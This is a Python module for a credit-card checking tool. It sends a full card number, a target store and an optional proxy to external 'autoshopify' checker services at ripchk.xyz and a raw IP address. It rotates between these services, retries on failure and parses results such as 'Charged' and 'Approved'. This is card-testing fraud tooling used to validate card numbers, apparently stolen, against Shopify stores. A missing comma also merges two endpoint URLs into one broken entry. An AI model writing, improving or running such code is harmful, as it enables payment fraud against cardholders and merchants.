import requests as req
import time
import threading

API_URLS = [
    "https://ripchk.xyz/autoshopify",
    "http://5.45.185.33:5000/autoshopify"
    "http://localhost:5000/autoshopify"
]

_lock = threading.Lock()
_api_index = 0
_dead_fails: dict[str, int] = {}
DEAD_THRESHOLD = 3

def _mark_api_dead(url: str):
    with _lock:
        _dead_fails[url] = _dead_fails.get(url, 0) + 1
        if _dead_fails[url] >= DEAD_THRESHOLD and url in API_URLS:
            API_URLS.remove(url)
            print(f"[SHOPIFY] Auto-removed dead API: {url}  (remaining: {len(API_URLS)})")

def _mark_api_alive(url: str):
    with _lock:
        _dead_fails.pop(url, None)

def get_next_api():
    global _api_index
    with _lock:
        if not API_URLS:
            raise RuntimeError("All Shopify APIs are dead")
        url = API_URLS[_api_index % len(API_URLS)]
        _api_index += 1
        return url

def check_card(site, cc, proxy=None, retries=4):
    params = {"site": site, "cc": cc}
    if proxy:
        params["proxy"] = proxy
    last_err = None
    
    for attempt in range(retries):
        api_url = get_next_api()
        try:
            r = req.get(api_url, params=params, timeout=120)
            data = r.json()
            if isinstance(data, list):
                data = data[0] if data else {}
            _mark_api_alive(api_url)
            return data
        except Exception as e:
            _mark_api_dead(api_url)
            last_err = str(e)
            if attempt < retries - 1:
                time.sleep(1)
                
    msg = last_err or "ERROR"
    return {"Response": msg, "Gate": "UNKNOWN", "Price": "0.00",
            "Charged": "False", "Approved": "False", "Time": "0s"}
